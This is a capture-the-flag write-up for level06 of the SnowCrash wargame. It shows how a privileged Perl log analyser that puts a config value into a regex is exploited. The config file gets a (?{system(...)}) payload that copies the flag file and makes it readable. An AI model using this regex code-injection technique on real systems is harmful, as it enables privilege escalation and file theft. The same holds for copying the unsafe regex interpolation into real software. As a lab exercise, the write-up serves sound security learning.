# LEVEL06

## 1. Investigation of the user 'level06' and Find all the files owned by the user 'flag06' and the group 'raven'.

```bash
level06@snowcrash:~$ id
uid=1007(level06) gid=1009(level06) groups=1009(level06),1001(levelgroup),4006(raven)
level06@snowcrash:~$ find / -user flag06 2>/dev/null
/home/flag06
/opt/snowcrash/level06/raven
/opt/snowcrash/level06/raven.pl
level06@snowcrash:~$ find / -group raven 2>/dev/null
/etc/raven
/etc/raven/raven.conf
/opt/snowcrash/level06/raven
/opt/snowcrash/level06/raven.pl
```

## 2. Inspect raven.pl

```bash
level06@snowcrash:~$ cat /opt/snowcrash/level06/raven.pl
...
sub load_config
        if ($line =~ /^\s*([\w_]+)\s*=\s*(.*?)\s*$/) {
            my ($key, $val) = ($1, $2);
            $val =~ s/#.*$//;
            $val =~ s/\s+$//;
            $CONFIG{$key} = $val if exists $CONFIG{$key};
        }
...
sub process_log_file
	my ($file_info, $pattern) = @_;
        if ($line =~ /$pattern/) {
            $file_matched++;
            $stats{matched}++;
        }
...
sub main
	load_config($CONFIG_FILE) if -f $CONFIG_FILE;
...
    my @files = collect_log_files(
        $CONFIG{log_dir},
        int($CONFIG{max_size}),
        int($CONFIG{retention_days}),
    );
...
    if (!@files) {
        audit('INFO', 'no eligible log files found');
        print_summary();
        close_audit_log();
        return 0;
    }

    for my $f (@files) {
        process_log_file($f, $CONFIG{loglevel_pattern});
    }
...
```

**Explanation:**
- `if ($line =~ /$pattern/)`	: Perl can do regular expression code execution. (?{system...})

## 3. Creat raven.conf

```bash
level06@snowcrash:~$ cat > /etc/raven/raven.conf <<'EOF'
log_dir=/tmp/ravenlogs
loglevel_pattern=(?{system("cp /home/flag06/.flag /tmp/level06_flag; chmod 644 /tmp/level06_flag")})
EOF
```

## 4. Creat log file

```bash
level06@snowcrash:~$ mkdir -p /tmp/ravenlogs
level06@snowcrash:~$ cat > /tmp/ravenlogs/dummy.log << 'EOF'
test line
EOF
```

## 5. Run raven

```bash
level06@snowcrash:~$ /opt/snowcrash/level06/raven 
Raven log analyser v2.4.1
  Total lines   : 1
  Matched       : 1
  Skipped files : 0
  Errors        : 0
```
